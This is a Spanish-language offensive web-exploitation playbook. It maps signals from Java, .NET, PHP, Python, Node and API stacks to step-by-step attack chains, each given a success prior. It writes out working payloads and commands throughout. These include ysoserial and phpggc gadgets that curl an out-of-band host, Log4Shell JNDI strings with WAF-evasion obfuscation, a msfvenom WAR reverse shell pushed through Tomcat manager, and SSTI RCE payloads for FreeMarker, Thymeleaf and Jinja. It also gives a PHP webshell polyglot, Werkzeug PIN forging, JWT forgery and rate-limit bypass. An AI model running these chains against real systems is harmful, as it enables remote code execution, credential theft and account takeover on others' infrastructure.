# WEB APP STACKS — mapa señales→cadenas

> Minado de: PayloadsAllTheThings (secciones web), OWASP WSTG highlights, PortSwigger Academy topics (labs citados como refs), técnica-first de boxes web retiradas (moamenbasel/htb-writeups categoría web). PRIOR = frecuencia real 0-1; cadena que requiere auth baja prior, PERO señales previas (creds filtradas, endpoint abierto) lo suben.

## JAVA STACK (+ .NET family)

### Deser Java — ysoserial y elección de gadget | PRIOR: 0.55
- SEÑALES: base64 que empieza `rO0AB` (= magic `\xac\xed\x00\x05`); `Content-Type: application/x-java-serialized-object`; puertos RMI 1099/JRMP; cookies sesión Java enormes y opacas; stack traces con `ObjectInputStream.readObject`.
- CADENA: 1) confirmar magic bytes (sin ellos NO es deser Java) → 2) fingerprintear classpath: objeto corrupto → leer ClassNotFoundException del stack trace; dependencias expuestas (`WEB-INF/lib` filtrado, `.git`, backups) → 3) gadget según JDK+libs: **Java ≤8** → `CommonsCollections6` (más estable), fallback `CommonsBeanutils1`; **Java 9+** rompe gadgets reflection-interna → preferir `CommonsBeanutils1` o chains del framework presente (Hibernate/Spring según libs confirmadas) → 4) `java -jar ysoserial.jar CommonsCollections6 'curl http://OOB/c' > p.bin` → 5) entregar raw/b64/JSON-wrapped según el endpoint → 6) canary OOB (interactsh) ANTES de reverse shell.
- ASSETS: ysoserial.jar; burp ext "Java Serial Killer"; wrapper propio probe-rO0AB (detecta magic + envuelve b64).
- CONFUSIONES: probar CommonsCollections1 contra JDK moderno (roto ≥8u71); asumir blob base64 largo = deser Java; confundir gadget roto con "no explotable".
- REFS: PAT Insecure Deserialization (tabla gadget↔deps↔versión); PS Academy labs "Modifying serialized objects" / "Using application-specific gadget chain".

### Log4Shell CVE-2021-44228 checklist pre vs post-auth | PRIOR: 0.45
- SEÑALES: stack Java cualquiera con logging de user-input (login forms, search, error pages); banner/version log4j-core < 2.17.1; interna corporativa unpatched es lo frecuente real hoy.
- CADENA: 1) SIEMPRE canary OOB primero, nunca payload directo: `${jndi:ldap://<id>.oob/a}` — el hit es BLIND vía logging, no respuesta → 2) recorrer TODOS los receptáculos: UA, Referer, X-Forwarded-For, headers custom, params, body JSON → 3) clasificar PRE-auth (UA/params en login, 404 pages) vs POST-auth (search bar, campos de perfil post-login) — si el header llega al logger antes de auth, es pre-auth aunque la página requiera login → 4) confirmado canal: rogue LDAP/JNDI server (`rogue-jndi` o JNDI-exploit tools) devolviendo Reference a TU http server sirviendo clase con comando reverso → catch → 5) si regex-WAF bloquea `${jndi:`: ofuscación `${${lower:j}${lower:n}d${lower:i}:${lower:l}dap://...}`.
- ASSETS: interactsh client; rogue-jndi / JNDIExploit kit; script multi-vector fuzz headers+params.
- CONFUSIONES: esperar reflejo del payload en response (es blind: sin canary hay falso negativo); testear solo User-Agent perdiendo vectores reales (form params/body); ignorar CVE-2021-45046 (2.16 aún RCE-en-condiciones) y 45117 (DoS).
- REFS: PAT Log4Shell (obfuscation cheatsheet); moamenbasel serie htb-log4shell categoría web retired.

### Spring Boot / actuator / Spring4Shell | PRIOR: 0.5
- SEÑALES: whitelabel error page ("There was an unexpected error..."); header `X-Application-Context`; `/actuator/*` abierto; SpEL en cualquier parte evaluada (`#{...}`).
- CADENA: 1) fuzz `/actuator/{env,heapdump,gateway,jolokia,beans,mappings}` → 2) `env`: creds tras `***`; `heapdump`: descargar y grepear secrets/tokens (con MAT o strings+grep) → 3) Spring Cloud Gateway CVE-2022-22947: crear route con filter SpEL (`AddResponseHeader` + `T(java.lang.Runtime)...exec("cmd")`) y llamarla → 4) Spring4Shell CVE-2022-22965 SOLO si se cumplen TODAS: JDK≥9 AND despliegue war-on-Tomcat (NO jar embebido) AND Spring Framework <5.2.20/<5.3.18 → PoC público vía property binding escribe JSP en webroot → trigger URL.
- ASSETS: nuclei `-t exposures/springboot`; heapdump analyzer (MAT/jhat); curl templates CVE-2022-22947/22965.
- CONFUSIONES: intentar Spring4Shell contra Boot-jar-embebido (no aplica, falta Tomcat war); confundir `${}` (property placeholder, NO evaluación) con `#{}` (SpEL sí evalúa); atacar gateway API sin confirmar Spring Cloud Gateway activo.
- REFS: PAT spring-boot-notes; PortSwigger topic Spring; WSTG-CFG.

### Tomcat Manager creds → WAR deploy | PRIOR: 0.7
- SEÑALES: puerto 8080/80 banner Apache-Coyote; 401 realm "Tomcat Manager Application"; creds default o reutilizadas (filtradas en configs previas: `tomcat-users.xml`, `*.properties`, backups, git leaks).
- CADENA: 1) defaults + cred-reuse de otros servicios → 2) confirmar login manager/html → 3) `msfvenom -p java/jsp_shell_reverse_tcp LHOST=x LPORT=y -f war > r.war` → 4) subir por form HTML o `curl -u u:p -T r.war 'http://T/manager/text/deploy?path=/x'` → 5) hit `http://T/x/*.jsp` → rev shell.
- ASSETS: msfvenom; helper curl manager-text-deploy; wordlist defaults tomcat.
- CONFUSIONES: olvidar `/manager/text` cuando /html está bloqueado por role manager-script; roles distintos gui/script limitan vectores; ignorar AJP 8009/GhostCat CVE-2020-1938 cuando manager está cerrado pero AJP expuesto.
- REFS: PAT Reverse Shell Cheatsheet; hacktricks tomcat-manager; moamenbasel serie Tomcat.

### JDWP / RMI / JMX debug ports | PRIOR: 0.35
- SEÑALES: nmap reporta `jdwp`/`jdwp-diag` (servicio dt_socket, típicamente 8000-9000); puerto 1099 (RMI registry); `/proc/<pid>/cmdline` con `-agentlib:jdwp` o `-Xdebug` tras foothold.
- CADENA: 1) confirmar handshake JDWP (`JDWP-Handshake` bytes) → 2) `jdwp-shellifier.py`: attach → breakpoint en método común (java.lang.String.indexOf) → evaluar código → `Runtime.exec()` → shell → 3) RMI/JMX: `remote-method-guesser` (`rmg`) enumera bound names/métodos y lanza ataques deser conocidos sobre métodos que reciben Object; JMX con auth default probed primero.
- ASSETS: jdwp-shellifier.py; remote-method-guesser (rmg) binary; ysoserial JRMPListener como catchpoint.
- CONFUSIONES: JDDP abierto puede ser leftover de dev (verificar binding: a veces solo 127.0.0.1 → pivotar vía SSRF/LFI no directo); bound names enumerables ≠ exploit inmediato; confundir RMI registry cerrado en el banner con servicio muerto.
- REFS: PAT Java Debug Wire Protocol sección; rmg docs (qtc-t3st).

### ASP.NET ViewState recon→RCE | PRIOR: 0.4
- SEÑALES: form aspx con hidden `__VIEWSTATE` gigante; header `X-AspNet-Version`; cookie `ASP.NET_SessionId`; IIS banner.
- CADENA: 1) decode ViewState (viewstategen online u otros decoders b64→ObjRef graph): ver tipos internos sin ejecutar nada → 2) detectar si valida MAC: editar sutilmente y comparar error/diff → 3) buscar disclosure de `web.config` (backups `.config.bak`, directory listing, source discloses) → extraer `<machineKey validationKey decryptionKey>` → 4) con machineKey: YSoSerial.net genera payload deserializado firmado con esa key → sustituir __VIEWSTATE → hit → RCE.
- ASSETS: YSoSerial.net (formatos/claims según formatter .NET del target); viewstategen decode; regex extractor machineKey sobre dumps web.config.
- CONFUSIONES: esperarViewState-RCE black-box total — casi imposible sin machineKey o CVE muy específico por versión (__EVENTVALIDATION es otra cosa); asumir que un error al tamper confirma MAC off (leer diff exacto).
- REFS: PAT viewstate notes; ysoserial.net docs/repo pwntester.

### SSTI engines Java — FreeMarker / Velocity / Thymeleaf | PRIOR: 0.5
- SEÑALES: panel admin con plantillas editables (CMS/headless, email templates, PDF generators); delimitadores visibles `${}`, `<#assign>`, `$class`, `#{}` renderizados; stack traces con freemarker/velocity.
- CADENA: 1) detección aritmética por delimitador: `${7*7}`, `49` en output = engine identificado → 2) FreeMarker escape: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`; sandbox restringido → rutas alternativas documentadas en PAT (TemplateModel introspection, `.class` chains) → 3) Velocity: usar `$class.inspect("java.lang.Runtime")` introspection para alcanzar exec → 4) Thymeleaf/Spring: `__${T(java.lang.Runtime).getRuntime().exec("id")}__::..`.
- ASSETS: cheat-sheet propia engines→delimiters→escape chains; sandbox local por engine para validar payload antes de tocar target.
- CONFUSIONES: el mismo `${}` existe en múltiples engines (FreeMarker≠Velocity≠Thymeleaf — sintaxis de escape distinta, mirar delimitadores secundarios antes de disparar); probar payloads RCE directos antes de confirmar evaluación server-side (JS templating client-side es falso positivo común).
- REFS: PAT SSTI (Tabla engines + escapes server-side); PS Academy topic "Server-side template injection" (incl. lab cross-site scripting a veces confundido).

## PHP MODERNO

### Deser PHP moderno — composer/vendor + phpggc | PRIOR: 0.55
- SEÑALES: input/cookie con `O:N:"CLASS":...` o base64 que decodea a eso; código fuente expuesto (`.git`, backups, LFI) mostrando `unserialize($user_input)`; directorios `composer.lock`/`vendor/` legibles tras source-disclosure = mapa de gadget hunting.
- CADENA: 1) localizar sinks `unserialize()` alcanzables desde user input (via LFI/source leaks) → 2) leer `composer.lock`: lista EXACTA de componentes y versiones instaladas → 3) matchear con gadget chains de **PHPGGC**: Symfony → `Symfony/RCE*`, Laravel → `Laravel/RCE1..RCE9` (según versión/componentes), Monolog→RCE etc.; consultar tabla README phpggc gadget↔deps → 4) `phpggc Laravel/RCE1 'curl http://OOB/c' -b` (b64 ready) → entregar → 5) igual que Java: canary OOB primero, rev shell después.
- ASSETS: phpggc (+ docker sandbox propio con las versiones de composer.lock para validar chain ANTES de tocar target); greps `grep -rn "unserialize"` sobre fuente filtrada; script local composer-install + chain-finder.
- CONFUSIONES: disparar Laravel/RCE1 cuando composer.lock muestra otra versión (gadget roto ≠ no explotable, iterar chains); confundir JSON con serialize() output; ignorar sinks phar:// (ver patrón uploads) porque unserialize aparece vía file operations también.
- REFS: PAT Insecure Deserialization - PHP; PHPGGC repo README tabla gadget↔deps↔versión; PS Academy lab "Using PHAR deserialization".

### Upload filters bypass matrix | PRIOR: 0.8
- SEÑALES: cualquier file upload funcional; mensajes de error revelando qué eje del filtro falló (extensión vs content-type vs validación imagen).
- CADENA — orden por tasa de éxito real:

| Vector | Cuándo aplica | Nota |
|---|---|---|
| Exts olvidadas `.phar .phtml .php5 .shtml` | denylist incompleto | probar ANTES de lo clever |
| Doble extensión `x.php.jpg` | Apache mod_mime behavior-dependent | resultados varían por handler: verificar |
| Content-type spoof + magic bytes | check client-side o mime_content_type laxo | `Content-Type: image/jpeg` + header válido |
| exif polyglot | getimagesize()/validación imagen server-side | `exiftool -Comment='<?php system($_GET["c"]); ?>' x.jpg && mv x.jpg x.php.jpg` |
| phar stream wrapper | PHP app llama file_exists/is_dir/etc sobre ruta user-controlled | serializo metadata via phar:// dispara unserialize SIN importar extensión |
| `.htaccess` AddType | Apache + AllowOverride All: `AddType application/x-httpd-php .png` | subir .htaccess + shell.png |

- Sin exec posible: pivotear SSI / SVG-XSS / path-traversal al guardar archivo (filename `../../public/shell.php`)
- CONFUSIONES: atribuir fallos del bypass a nginx cuando el handler es fastcgi/proxy pasado por location regex; abandonar subidas válidas NO-ejecutables (phar vía file ops sigue viva); null byte `x.php%00.jpg` tratado como universal (es legacy/filesystem-specific).
- REFS: PAT File Upload cheatsheet (tabla equivalente ampliada); WSTG-BUSF; moamenbasel categoría upload chains.

## PYTHON APPS

### Flask/Django misconfigs + Jinja SSTI + Werkzeug PIN | PRIOR: 0.45
- SEÑALES: traceback Werkzeug completo en prod (DEBUG=True); error pages Django filtrando settings/paths; cookie Flask `eyJ...` ItsDangerous; fuente expuesta con `eval()`/`exec()`/pickle firmado; `/console` Werkzeug accesible.
- CADENA A (eval/pickle): fuente usa eval/exec/pickle sobre input → clonar firma si SECRET_KEY leakada (configs/git) → pickle válido firmado → RCE al consumirlo.
- CADENA B (Jinja escapes): detectar `{{7*7}}`→49; escalar por nivel de sandbox: 1) `{{config.SECRET_KEY}}` 2) `{{ ''.__class__.__mro__[1].__subclasses__() }}` 3) `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` 4) fallbacks si config bloqueada: `{{lipsum.__globals__['os'].popen('id').read()}}`, `{{ cycler.__init__.__globals__.os.popen(...) }}`. Template-confusion: `{{ }}` también es Vue/Angular client-side — confirmar que el server evaluó antes de llamarlo SSTI.
- CADENA C (Werkzeug PIN): recoger ingredientes vía LFI/traces previos (username `/proc/self/status`, appname/modname del traceback, MAC `/sys/class/net/eth0/address`, `/etc/machine-id`, `/proc/self/cgroup`) → aplicar algoritmo público de `get_pin_and_cookie_name` de la versión EXACTA (varía entre releases) → unlock /console vía túnel/SOCKS si red interna.
- ASSETS: gist werkzeug-pin-generator; flask-unsign (crack/forge cookies); plantilla jinja-escape-prober por nivel.
- CONFUSIONES: asumir Jinja sin sandbox (muchas installs son SandboxedEnvironment); tomar template client-side por SSTI; recomputar PIN sin contrastar la implementación de la versión.
- REFS: PAT SSTI (Jinja escape chains); PAT Insecure Deserialization-Python; PS Academy topic Server-side template injection.

## NODE.JS

### Prototype Pollution detección→RCE | PRIOR: 0.4
- SEÑALES: query parsers tipo `qs` (`a[b]=c`), deep-merge handlers, options con defaults heredados; respuestas con campos que nunca enviaste.
- CADENA A (detección): tres entradas: JSON `{"__proto__":{"polluted":"yes"}}` · query-bracket `/?a[__proto__][polluted]=yes` · form-urlencoded igual estructura; verificar por reflejo indirecto vs baseline.
- CADENA B (gadget→RCE): contaminación ≠ explotable — buscar gadget en bundle JS leído: función npm que lea option-object heredando prototipo (middlewares, view engines, opciones spawn/exec). Pollutar la propiedad exacta que esa llamada lee → gadget clásico: opciones de child_process (NODE_OPTIONS/shell/argv) o path poisoning justo antes del spawn.
- ASSETS: burp matcher pasivo proto-diff; catálogo grepable de gadgets publicados (serie snyk "prototype pollution gadget"); node-serialize wrapper si aparece ese paquete.
- CONFUSIONES: "contaminé Object.prototype" ≠ "tengo RCE"; asignación directa vs `Object.defineProperty`; TypeScript/bundlers pueden dar falsos negativos en detección.
- REFS: PAT Prototype Pollution; PS Academy topic Prototype pollution; snyk.io serie gadgets.

### ReDoS honesto + Source maps leaks | PRIOR: 0.45
- SEÑALES-ReDoS: latencia NO lineal al duplicar segmentos repetitivos en inputs con regex (emails/slugs/dates); medir curl timing, curva exponencial = backtracking.
- SEÑALES-Sourcemaps: `//# sourceMappingURL=` al final de bundles recolectados; `.map` accesible junto al bundle.
- CADENA-ReDoS: contraste ANTES de reportar crítico: ¿qué ventana real abre? Brute-force durante hang evitando rate-limit counters · DOS puntual a víctima mientras otra acción pasa inadvertida. Sin escenario aprovechable → hallazgo informativo.
- CADENA-Sourcemaps: katana/grep recoge sourceMappingURL de todos los JS públicos → descargar .map y parsear fuentes originales (estructura de carpetas, rutas internas, TODOs, secrets olvidados, endpoints admin no documentados) → probar cada endpoint descubierto contra recon normal.
- ASSETS: script sourcemap-extractor (descarga+parsea sourcesContent de todos los maps encontrados); curl timing harness para curvas ReDoS.
- CONFUSIONES-ReDoS: sobrevalorarlo sin ventana atacable; medir delays solo client-side vs server-side; asumir reseteo de counters sin verificar backend. Sourcemaps: sourcesContent puede venir vacío/stripped; varios chunks con maps distintos — barrer todo antes de cerrar recon.
- REFS: PAT ReDoS; PS Academy topics ReDoS/lab source-map refs; WSTG infoleak review.


## API-FIRST MODERNA

### GraphQL introspection→enumeration/mutations/batching/aliasing | PRIOR: 0.6
- SEÑALES: POST a `/graphql` responde JSON típico; playgrounds/GraphiQL en rutas comunes (/graphql, /api/graphql); errores verbose que sugieren nombres de campos ("Did you mean...").
- CADENA: 1) introspection full: `{__schema{types{name fields{name}}}}` → dump schema completo → 2) si bloquean introspection: bruteforce de queries/mutations vía field suggestions (los errores revelan vecinos) — enumerar mutations con names probables (login/register/updatePassword/deleteUser...) → 3) mapear todos los objetos accesibles por ID (int/UUID) usando dos cuentas A/B como en BOLA → 4) batching attack: envolver múltiples operaciones en un solo HTTP request (`[{q1},{q2},...]`) para multiplicar intentos de login/MFA y bypasear rate limits por-request → 5) aliasing: repetir el mismo field N veces dentro de una query (100+ alias) para amplificar enumeración/brute-force por request.
- ASSETS: script graphql-prober (introspection dump + field-suggestion bruteforce); Colecciones Burp con mutations probadas; note del stack backend común (Apollo/GraphQL Yoga configs depth-limit).
- CONFUSIONES: dar por muerto el endpoint porque introspection está off (field suggestions suelen quedar); batching sin medir primero cuál rate-limit aplica (por request vs por query vs por token); confundir depth limit rejection con "mutation no existe".
- REFS: PAT GraphQL (introspection y batching cheatsheet); PS Academy topic GraphQL API; moamenbasel categoría GraphQL retired.

### WebSockets message-injection post-auth | PRIOR: 0.5
- SEÑALES: upgrade `wss://` / `ws://` visible en DevTools Network WS filter; apps colaborativas/chat/paneles live (maps, monitoring, admin dashboards); token de sesión reutilizado tras handshake.
- CADENA: 1) capturar mensajes legítimos con cliente WS (websocat/Burp WS interceptor) aprender formato frames JSON evento/tipo/datos → 2) replay + mutación sistemática campo a campo IGUAL que HTTP pero sobre frames: cambiar IDs destino/tipo de mensaje/opcodes no validados → 3) probar inyección de comandos/SQL/pickle según qué hace el handler server-side con cada campo (handlers JS reinterpretan `__proto__` también aquí) → 4) cross-user: colarse en canales/salas ajenos manipulando IDs de subscripción (equivalente BOLA de REST) → 5) auth post-handshake débil: pruebas conectar SIN token o reusar token expirado.
- ASSETS: websocat; burp WebSocket interception + matchers custom para respuestas asíncronas.
- CONFUSIONES: asumir no hay superficie porque no se ve en gobuster/nmap; tratar los frames como solo chat/UX cuando en realidad son comandos al servidor con lógica real; olvidar que al igual que HTTP hay OPTIONS/CORS/handshake secuestro CSRF posible en algunos servidores.
- REFS: PAT WebSockets topic página (cross-site websocket hijacking notes); PS Academy WebSockets topic series; OWASP WSTG-WS.


### JWT claims-table sistemático (alg/kid/jku/RS↔HS) | PRIOR: 0.85
- SEÑALES: `Authorization: Bearer eyJ...`; tokens también en cookies/localStorage; backend Spring Security/API gateway con endpoints que decodifican y confían en claims delegados.
- CADENA (tabla de ataque — probar TODAS): 1) decode header+payload b64, nada más: ver alg, kid, jku, exp, rol 2) `alg:none`: quitar signature, header `{"alg":"none"}` → válido si lib lo acepta 3) confusion RS256→HS256: re-firmar el token HS256 usando la PUBLIC key del JWKS como secret 4) `kid`: path traversal o inyección SQL si el server construye filename/query desde kid 5) `jku`/`x5u`: apuntar a URL propia sirviendo la key maliciosa (requiere whitelist deshabilitada/inexistente) 6) claims sin validar: exp/nbf/iss/aud ignorados → replay + swap sub/role/email entre cuentas A/B propias 7) weak secret HS256: crackeo offline jwt_tool/hashcat.
- ASSETS: jwt_tool.py (automatiza todos los vectores anteriores); hashcat modos JWT; dos cuentas propias para diff de claims.
- CONFUSIONES: `alg none` hoy suele estar parcheado (verificar comportamiento real antes de descartar ni asumir); RS↔HS requiere exactamente la public key original; jku solo funciona si no hay whitelist de URLs de keys; kid-inyección depende del call-site backend (leer código/filter si hay source leak).
- REFS: PAT JWT (secciones attack completas); PS Academy topic JWT attacks; WSTG-API testing.

### REST IDOR vs BOLA sistemática + JSON quirks | PRIOR: 0.9
- SEÑALES: APIs /api/v*/, swagger.json/openapi.yaml expuesto; IDs secuenciales int O UUIDs consistentes repetidos entre endpoints; respuestas JSON con campos cliente/server-side mezclados.
- CADENA IDOR/BOLA: 1) descubrir TODOS los endpoints (swagger, JS bundles, GraphQL schema) 2) DOS cuentas A/B con datos propios 3) por cada endpoint con ID en path/body: request de A con ID de B, comparar byte a byte → datos de B = BOLA confirmada 4) métodos alternativos PUT/PATCH/DELETE aunque el frontend solo use GET 5) al confirmar patrón: masificar moderado (`ffuf -w <(seq 1 10000)`) SOLO en 3-5 endpoints de alto valor 6) BOLA ≠ solo leer: probar modificar/borrar objetos ajenos (transferencias/direcciones/roles = impacto real).
- CADENA JSON quirks: HPP (`?a=1&a=2`, separators `;` en PHP): backends parsean distinto (first/last/array) → lógica de autorización distinta entre frontend y backend se puede explotar 2) duplicate keys JSON: parsers divergen (JS/chrome guardan último, Python/ruby primeros) → validación sobre una key, ejecución sobre otra 3) type juggling PHP: `"0e123"==...` magic hashes md5("240610708")="0e..." para comparaciones débiles == 4) mass assignment: frameworks pueblan atributos desde body → patchear campo role/isAdmin que el frontend nunca envía pero el modelo acepta.
- ASSETS: ffuf+wordlist de IDs; script json-quirl-prober (envía duplicados/HPP/type variants y loggea diffs); colección Burp A/B auto-compare response-diff.
- CONFUSIONES: probar solo GET cuando el impacto real está en mutaciones; creer que UUID = protección (son predecibles si son v1 o consecutivos v4 incompletos); reportar "posible IDOR" sin PoC con datos reales cruzados entre cuentas propias; confundir error handler null response con acceso denegado real.
- REFS: PAT API testing methodology; PS Academy topics Access control + API testing labs; OWASP API Top 10 (BOLA/mass assignment).

---
> Nota final priorización honesta: IDOR/BOLA+JWT son los patrones de mayor retorno medio (PRIOR .85-.9); deser Java y SSTI Java quedan en .5 porque exigen fingerprint fino o auth previa; una sola señal previa (cred filtrada, actuator abierto, source leak) SUBE el prior efectivo de su cadena una categoría completa — recalcular siempre contra las señales visibles del target, nunca contra el promedio.
